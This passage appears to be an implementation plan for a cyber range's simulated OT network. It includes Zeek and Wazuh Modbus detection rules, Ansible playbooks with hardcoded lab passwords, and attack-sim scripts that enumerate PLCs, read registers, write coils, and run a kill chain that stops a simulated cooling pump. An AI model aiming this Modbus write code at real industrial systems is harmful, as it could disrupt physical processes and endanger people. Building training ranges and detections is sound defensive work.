    if (c$id$orig_h !in known_hmis) {
        NOTICE([
            $note=Modbus_Write_From_Unknown,
            $conn=c,
            $msg=fmt("Modbus multi-write from non-HMI: %s -> %s", c$id$orig_h, c$id$resp_h),
            $identifier=cat(c$id$orig_h)
        ]);
    }
}

event new_connection(c: connection) {
    if (c$id$resp_p == 502/tcp && c$id$orig_h in redteam_net) {
        NOTICE([
            $note=PLC_Connection_From_Untrusted,
            $conn=c,
            $msg=fmt("PLC connection from red team network: %s -> %s", c$id$orig_h, c$id$resp_h),
            $identifier=cat(c$id$orig_h)
        ]);
    }
}
```

**Step 4: Create main tasks**

```yaml
# ansible/roles/zeek_ics/tasks/main.yml
---
- name: Add Zeek repository
  ansible.builtin.yum_repository:
    name: zeek
    description: Zeek Repository
    baseurl: "https://download.zeek.org/binary-packages/RHEL/9/$basearch/"
    gpgcheck: true
    gpgkey: https://download.zeek.org/binary-packages/RHEL/9/zeek-key.gpg
    enabled: true

- name: Install Zeek
  ansible.builtin.dnf:
    name: zeek
    state: present

- name: Create Zeek log directory
  ansible.builtin.file:
    path: "{{ zeek_log_dir }}"
    state: directory
    mode: '0755'

- name: Configure Zeek node.cfg for ICS monitoring
  ansible.builtin.copy:
    dest: /opt/zeek/etc/node.cfg
    mode: '0644'
    content: |
      [zeek]
      type=standalone
      host=localhost
      interface={{ zeek_interface }}

- name: Configure Zeek networks.cfg
  ansible.builtin.copy:
    dest: /opt/zeek/etc/networks.cfg
    mode: '0644'
    content: |
      # OT Networks
      10.10.20.0/24    Seneca Falls OT
      10.10.30.0/24    Mohawk Ridge OT
      # Corporate
      10.10.10.0/24    Corporate HQ
      # Red Team
      10.10.99.0/24    Red Team

- name: Deploy ICS-specific Zeek configuration
  ansible.builtin.template:
    src: local.zeek.j2
    dest: /opt/zeek/share/zeek/site/local.zeek
    mode: '0644'
  notify: Restart Zeek

- name: Add Zeek to PATH
  ansible.builtin.copy:
    dest: /etc/profile.d/zeek.sh
    mode: '0644'
    content: |
      export PATH=$PATH:/opt/zeek/bin

- name: Deploy Zeek
  ansible.builtin.shell: |
    /opt/zeek/bin/zeekctl deploy
  args:
    executable: /bin/bash
  changed_when: true
```

**Step 5: Commit**

```bash
git add ansible/roles/zeek_ics/
git commit -m "feat(ansible): add Zeek ICS monitoring role"
```

---

## Task 10: Ansible - OT Simulation Playbook

**Files:**
- Create: `ansible/playbooks/13-ot-simulation.yml`

**Step 1: Create playbook**

```yaml
# ansible/playbooks/13-ot-simulation.yml
---
- name: Phase 13a - Deploy OpenPLC on PLCs
  hosts: ot_plcs
  become: true
  gather_facts: true
  vars:
    ansible_user: cyberrange
    ansible_ssh_pass: "Cyberrange123!"
    ansible_become_pass: "Cyberrange123!"
  roles:
    - openplc

- name: Phase 13b - Deploy OT Simulations
  hosts: ot_plcs
  become: true
  gather_facts: true
  vars:
    ansible_user: cyberrange
    ansible_ssh_pass: "Cyberrange123!"
    ansible_become_pass: "Cyberrange123!"
  roles:
    - ot_simulation

- name: Phase 13c - Deploy FUXA HMI
  hosts: ot_hmis
  become: true
  gather_facts: true
  vars:
    ansible_user: cyberrange
    ansible_ssh_pass: "Cyberrange123!"
    ansible_become_pass: "Cyberrange123!"
  roles:
    - fuxa

- name: Phase 13d - Deploy Zeek ICS on SIEM
  hosts: ESN-DEF-SIEM01
  become: true
  gather_facts: true
  vars:
    ansible_user: cyberrange
    ansible_ssh_pass: "Cyberrange123!"
    ansible_become_pass: "Cyberrange123!"
  roles:
    - zeek_ics

- name: Phase 13e - Deploy Wazuh agents on OT Linux hosts
  hosts: ot_plcs:ot_hmis
  become: true
  gather_facts: true
  vars:
    ansible_user: cyberrange
    ansible_ssh_pass: "Cyberrange123!"
    ansible_become_pass: "Cyberrange123!"
  tasks:
    - name: Install Wazuh agent (Linux)
      ansible.builtin.include_role:
        name: wazuh_agent
      vars:
        wazuh_agent_linux: true
```

**Step 2: Update site.yml to include new playbook**

Add to `ansible/site.yml`:

```yaml
- name: Phase 13 - OT Simulation
  import_playbook: playbooks/13-ot-simulation.yml
```

**Step 3: Commit**

```bash
git add ansible/playbooks/13-ot-simulation.yml ansible/site.yml
git commit -m "feat(ansible): add OT simulation playbook"
```

---

## Task 11: Attack-Sim - Modbus Enumeration Script

**Files:**
- Create: `attack-sim/atomic-attacks/modbus_enum.py`

**Step 1: Create script**

```python
#!/usr/bin/env python3
# attack-sim/atomic-attacks/modbus_enum.py
"""
Modbus Device Enumeration - T0802

Scans for Modbus devices and enumerates unit IDs on target network.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T0802"
TECHNIQUE_NAME = "Modbus Device Enumeration"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute Modbus enumeration."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)

    # Target OT networks
    targets = [
        ("10.10.20.61", "ESN-SF-PLC01 (Cooling)"),
        ("10.10.20.62", "ESN-SF-PLC02 (Turbine)"),
        ("10.10.30.61", "ESN-MR-PLC01 (Radiation)"),
    ]

    output_callback(f"\n[*] Scanning for Modbus devices on OT networks...")

    success = True
    for ip, desc in targets:
        output_callback(f"\n[*] Probing {desc} at {ip}:502")

        # Use nmap with Modbus scripts
        result = executor.run(
            technique_id=TECHNIQUE_ID,
            technique_name=TECHNIQUE_NAME,
            tool="nmap",
            args=[
                "-sT", "-p", "502",
                "--script", "modbus-discover",
                ip,
            ],
        )

        if not result.success:
            success = False

    if success:
        output_callback("\n[+] Modbus enumeration complete!")
        output_callback("    Found 3 Modbus devices on OT networks")

    return success


def main():
    """CLI entry point."""
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, "OT Networks", args.dry_run)
    success = run(config, difficulty, logger, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")

    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
git add attack-sim/atomic-attacks/modbus_enum.py
git commit -m "feat(attack-sim): add Modbus enumeration atomic attack"
```

---

## Task 12: Attack-Sim - Modbus Read Script

**Files:**
- Create: `attack-sim/atomic-attacks/modbus_read.py`

**Step 1: Create script**

```python
#!/usr/bin/env python3
# attack-sim/atomic-attacks/modbus_read.py
"""
Modbus Register Read - T0801

Reads holding registers and coils from PLCs to enumerate process values.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T0801"
TECHNIQUE_NAME = "Modbus Register Read"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
    target_ip: str = "10.10.20.61",
) -> bool:
    """Execute Modbus read attack."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)

    output_callback(f"\n[*] Reading Modbus registers from {target_ip}")

    # Python command to read registers
    read_script = f'''
from pymodbus.client import ModbusTcpClient
client = ModbusTcpClient("{target_ip}", port=502)
client.connect()

print("[*] Reading Holding Registers 0-10:")
result = client.read_holding_registers(0, 10)
if not result.isError():
    for i, val in enumerate(result.registers):
        print(f"  Register {{i}}: {{val}}")

print("[*] Reading Coils 0-4:")
result = client.read_coils(0, 4)
if not result.isError():
    for i, val in enumerate(result.bits[:4]):
        print(f"  Coil {{i}}: {{'ON' if val else 'OFF'}}")

client.close()
'''

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="python3",
        args=["-c", read_script],
    )

    if result.success:
        output_callback("\n[+] Register read complete!")
        output_callback("    Process values extracted from PLC")

    return result.success


def main():
    """CLI entry point."""
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    parser.add_argument("--target", "-t", default="10.10.20.61", help="Target PLC IP")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, args.target, args.dry_run)
    success = run(config, difficulty, logger, args.dry_run, target_ip=args.target)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")

    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
git add attack-sim/atomic-attacks/modbus_read.py
git commit -m "feat(attack-sim): add Modbus read atomic attack"
```

---

## Task 13: Attack-Sim - Modbus Write Script

**Files:**
- Create: `attack-sim/atomic-attacks/modbus_write.py`

**Step 1: Create script**

```python
#!/usr/bin/env python3
# attack-sim/atomic-attacks/modbus_write.py
"""
Modbus Coil/Register Write - T0855

Writes to PLC coils and registers to manipulate process control.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T0855"
TECHNIQUE_NAME = "Modbus Write Attack"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
    target_ip: str = "10.10.20.61",
    coil: int = 0,
    value: bool = False,
) -> bool:
    """Execute Modbus write attack."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)

    action = "STOP" if not value else "START"
    output_callback(f"\n[*] Writing to Modbus coil on {target_ip}")
    output_callback(f"[*] Target: Coil {coil}, Action: {action}")

    # Python command to write coil
    write_script = f'''
from pymodbus.client import ModbusTcpClient
client = ModbusTcpClient("{target_ip}", port=502)
client.connect()

print("[*] Current coil state:")
result = client.read_coils({coil}, 1)
if not result.isError():
    print(f"  Coil {coil}: {{'ON' if result.bits[0] else 'OFF'}}")

print("[*] Writing new value...")
client.write_coil({coil}, {value})

print("[*] Verifying write:")
result = client.read_coils({coil}, 1)
if not result.isError():
    print(f"  Coil {coil}: {{'ON' if result.bits[0] else 'OFF'}}")

client.close()
print("[+] Write complete")
'''

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="python3",
        args=["-c", write_script],
    )

    if result.success:
        output_callback(f"\n[+] Coil write complete!")
        output_callback(f"    Coil {coil} set to {'ON' if value else 'OFF'}")
        if coil == 0 and not value:
            output_callback("    [!] WARNING: Pump 1 stopped - temperature may rise!")

    return result.success


def main():
    """CLI entry point."""
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    parser.add_argument("--target", "-t", default="10.10.20.61", help="Target PLC IP")
    parser.add_argument("--coil", type=int, default=0, help="Coil number to write")
    parser.add_argument("--value", type=lambda x: x.lower() == 'true', default=False,
                        help="Value to write (true/false)")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, args.target, args.dry_run)
    success = run(config, difficulty, logger, args.dry_run,
                  target_ip=args.target, coil=args.coil, value=args.value)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")

    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
git add attack-sim/atomic-attacks/modbus_write.py
git commit -m "feat(attack-sim): add Modbus write atomic attack"
```

---

## Task 14: Attack-Sim - OT Sabotage Kill Chain

**Files:**
- Create: `attack-sim/killchains/ot_sabotage.py`

**Step 1: Create kill chain script**

```python
#!/usr/bin/env python3
# attack-sim/killchains/ot_sabotage.py
"""
OT Sabotage Kill Chain

Full attack chain from reconnaissance to process manipulation:
1. Scan OT network for Modbus devices
2. Enumerate PLC registers and coils
3. Read current process values
4. Write malicious values (stop cooling pump)
5. Observe HMI alarm response
"""

import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger

# Import atomic attacks
from atomic_attacks import modbus_enum, modbus_read, modbus_write


SCENARIO_NAME = "OT Sabotage"
SCENARIO_DESC = "ICS/OT attack chain targeting cooling water system"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute OT Sabotage kill chain."""

    output_callback("=" * 60)
    output_callback(f"  {SCENARIO_NAME}")
    output_callback(f"  {SCENARIO_DESC}")
    output_callback("=" * 60)

    target_plc = "10.10.20.61"  # ESN-SF-PLC01 Cooling Water

    # Phase 1: Reconnaissance
    output_callback("\n[PHASE 1] Reconnaissance - Modbus Device Discovery")
    output_callback("-" * 40)

    difficulty.wait("Scanning OT network...")
    success = modbus_enum.run(config, difficulty, logger, dry_run, output_callback)
    if not success and not dry_run:
        output_callback("[!] Reconnaissance failed, aborting")
        return False

    # Phase 2: Enumeration
    output_callback("\n[PHASE 2] Enumeration - Reading PLC Registers")
    output_callback("-" * 40)

    difficulty.wait("Enumerating registers...")
    success = modbus_read.run(config, difficulty, logger, dry_run, output_callback,
                               target_ip=target_plc)
    if not success and not dry_run:
        output_callback("[!] Enumeration failed, continuing anyway...")

    # Phase 3: Impact - Stop Cooling Pump
    output_callback("\n[PHASE 3] Impact - Stopping Cooling Water Pump")
    output_callback("-" * 40)
    output_callback("[!] WARNING: This will cause temperature to rise!")

    difficulty.wait("Preparing malicious write...")
    success = modbus_write.run(config, difficulty, logger, dry_run, output_callback,
                                target_ip=target_plc, coil=0, value=False)

    if success:
        output_callback("\n" + "=" * 60)
        output_callback("  ATTACK COMPLETE")
        output_callback("=" * 60)
        output_callback("\n[+] Cooling pump stopped")
        output_callback("[+] Temperature will begin rising")
        output_callback("[+] Check HMI for alarm conditions")
        output_callback("\n[*] Expected detections:")
        output_callback("    - Zeek: modbus.log write events")
        output_callback("    - Zeek: notice.log Modbus_Write_From_Unknown")
        output_callback("    - Wazuh: Rule 100101 (Modbus write from non-HMI)")
        output_callback("    - Wazuh: Rule 100104 (PLC connection from red team)")

    return success


def main():
    """CLI entry point."""
    import argparse
    parser = argparse.ArgumentParser(description=SCENARIO_DESC)
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(SCENARIO_NAME, args.difficulty, "OT Network", args.dry_run)
    success = run(config, difficulty, logger, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Operator log: {log_path}")
    print(f"[*] Answer key: {answer_path}")

    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
git add attack-sim/killchains/ot_sabotage.py
git commit -m "feat(attack-sim): add OT sabotage kill chain"
```

---

## Task 15: Attack-Sim - Update Menu with OT Attacks

**Files:**
- Modify: `attack-sim/menu.py`

**Step 1: Add OT attacks to menu**

Find the attack definitions section in `menu.py` and add:

```python
# Add to ATOMIC_ATTACKS list
("Modbus Enumeration", "modbus_enum", "T0802"),
("Modbus Read", "modbus_read", "T0801"),
("Modbus Write", "modbus_write", "T0855"),

# Add to KILLCHAINS list
("OT Sabotage", "ot_sabotage", "ICS attack chain"),
```

**Step 2: Commit**

```bash
git add attack-sim/menu.py
git commit -m "feat(attack-sim): add OT attacks to TUI menu"
```

---

## Task 16: Wazuh - OT Detection Rules

**Files:**
- Create: `ansible/roles/wazuh_server/files/ot_rules.xml`
- Modify: `ansible/roles/wazuh_server/tasks/main.yml`

**Step 1: Create OT rules file**

```xml
<!-- ansible/roles/wazuh_server/files/ot_rules.xml -->
<group name="ot,modbus,ics">

  <!-- Base rule for Zeek Modbus logs -->
  <rule id="100100" level="3">
    <decoded_as>json</decoded_as>
    <field name="zeek.log_type">modbus</field>
    <description>Modbus activity detected</description>
    <group>ot,modbus</group>
  </rule>

  <!-- Modbus write from non-HMI IP -->
  <rule id="100101" level="12">
    <if_sid>100100</if_sid>
    <field name="zeek.function" type="pcre2">write</field>
    <field name="src_ip" negate="yes" type="pcre2">10\.10\.20\.63|10\.10\.30\.62</field>
    <description>Modbus write from non-HMI IP: $(src_ip)</description>
    <group>ot,modbus,attack</group>
  </rule>

  <!-- Force single coil -->
  <rule id="100102" level="8">
    <if_sid>100100</if_sid>
    <field name="zeek.function">write_single_coil</field>
    <description>Modbus force single coil command</description>
    <group>ot,modbus</group>
  </rule>

  <!-- Force multiple coils -->
  <rule id="100103" level="10">
    <if_sid>100100</if_sid>
    <field name="zeek.function">write_multiple_coils</field>
    <description>Modbus force multiple coils command</description>
    <group>ot,modbus</group>
  </rule>

  <!-- PLC connection from red team network -->
  <rule id="100104" level="14">
    <if_sid>100100</if_sid>
    <field name="src_ip" type="pcre2">10\.10\.99\.</field>
    <description>PLC connection from red team network: $(src_ip)</description>
    <group>ot,modbus,attack,critical</group>
  </rule>

  <!-- Multiple failed Modbus requests -->
  <rule id="100105" level="8" frequency="5" timeframe="60">
    <if_matched_sid>100100</if_matched_sid>
    <field name="zeek.exception">true</field>
    <description>Multiple failed Modbus requests from $(src_ip)</description>
    <group>ot,modbus,scan</group>
  </rule>

  <!-- HMI login failure -->
  <rule id="100106" level="6">
    <decoded_as>json</decoded_as>
    <field name="program_name">fuxa</field>
    <match>authentication failed</match>
    <description>FUXA HMI login failure</description>
    <group>ot,hmi,authentication_failed</group>
  </rule>

  <!-- HMI config modified -->
  <rule id="100107" level="10">
    <if_sid>550</if_sid>
    <field name="file" type="pcre2">/opt/fuxa/data/</field>
    <description>FUXA HMI configuration file modified</description>
    <group>ot,hmi,integrity</group>
  </rule>

</group>
```

**Step 2: Add task to deploy rules**

Add to `ansible/roles/wazuh_server/tasks/main.yml`:

```yaml
- name: Deploy OT detection rules
  ansible.builtin.copy:
    src: ot_rules.xml
    dest: /var/ossec/etc/rules/ot_rules.xml
    mode: '0640'
    owner: wazuh
    group: wazuh
  notify: Restart Wazuh
```

**Step 3: Commit**

```bash
git add ansible/roles/wazuh_server/files/ot_rules.xml ansible/roles/wazuh_server/tasks/main.yml
git commit -m "feat(ansible): add Wazuh OT detection rules"
```

---

## Task 17: Update Inventory Script for OT VMs

**Files:**
- Modify: `scripts/import-tofu-to-ansible.py`

**Step 1: Add OT groups to inventory generation**

Add handling for `ot_plcs` and `ot_hmis` outputs in the inventory generation script. The script should create new inventory groups:

```yaml
ot_plcs:
  hosts:
    ESN-SF-PLC01:
      ansible_host: <floating_ip>
      internal_ip: 10.10.20.61
      ot_process_type: cooling
    ESN-SF-PLC02:
      ansible_host: <floating_ip>
      internal_ip: 10.10.20.62
      ot_process_type: turbine
    ESN-MR-PLC01:
      ansible_host: <floating_ip>
      internal_ip: 10.10.30.61
      ot_process_type: radiation

ot_hmis:
  hosts:
    ESN-SF-HMI02:
      ansible_host: <floating_ip>
      internal_ip: 10.10.20.63
    ESN-MR-HMI02:
      ansible_host: <floating_ip>
      internal_ip: 10.10.30.62
```

**Step 2: Commit**

```bash
git add scripts/import-tofu-to-ansible.py
git commit -m "feat(scripts): add OT VM groups to inventory generator"
```

---

## Task 18: Update Attack-Sim Config Template

**Files:**
- Modify: `ansible/roles/attack_simulation/templates/config.yml.j2`

**Step 1: Add OT targets**

Add OT target section to config template:

```yaml
# OT Targets
ot_targets:
  plcs:
    - name: ESN-SF-PLC01
      ip: 10.10.20.61
      process: cooling
      port: 502
    - name: ESN-SF-PLC02
      ip: 10.10.20.62
      process: turbine
      port: 502
    - name: ESN-MR-PLC01
      ip: 10.10.30.61
      process: radiation
      port: 502
  hmis:
    - name: ESN-SF-HMI02
      ip: 10.10.20.63
      port: 1881
    - name: ESN-MR-HMI02
      ip: 10.10.30.62
      port: 1881
```

**Step 2: Commit**

```bash
git add ansible/roles/attack_simulation/templates/config.yml.j2
git commit -m "feat(ansible): add OT targets to attack-sim config"
```

---

## Task 19: Validate OpenTofu Configuration

**Step 1: Initialize OpenTofu**

```bash
cd /root/SCRAM/.worktrees/ot-simulation/opentofu
tofu init
```

Expected: Provider plugins downloaded successfully

**Step 2: Validate configuration**

```bash
tofu validate
```

Expected: "Success! The configuration is valid."

**Step 3: Plan changes**

```bash
tofu plan -var-file=scram.tfvars
```

Expected: Plan shows 5 new instances, 5 new floating IPs, 5 new associations

**Step 4: Commit validation success**

```bash
git add -A
git commit -m "chore: validate OpenTofu configuration for OT VMs"
```

---

## Task 20: Final Integration Commit

**Step 1: Verify all files committed**

```bash
git status
```

Expected: Working tree clean

**Step 2: Create summary commit if needed**

```bash
git log --oneline -20
```

Review commits and ensure all changes are captured.

**Step 3: Push feature branch**

```bash
git push -u origin feature/ot-simulation
```

---

## Verification Checklist

After deployment, verify:

- [ ] OpenTofu creates 5 new VMs successfully
- [ ] OpenPLC web UI accessible on PLCs (port 8080)
- [ ] FUXA HMI accessible (port 1881)
- [ ] Modbus port 502 responds on PLCs
- [ ] Simulation scripts running and updating registers
- [ ] Zeek capturing Modbus traffic
- [ ] Wazuh receiving Zeek logs
- [ ] Attack scripts execute successfully from Kali
- [ ] Alerts generated in Wazuh for OT attacks
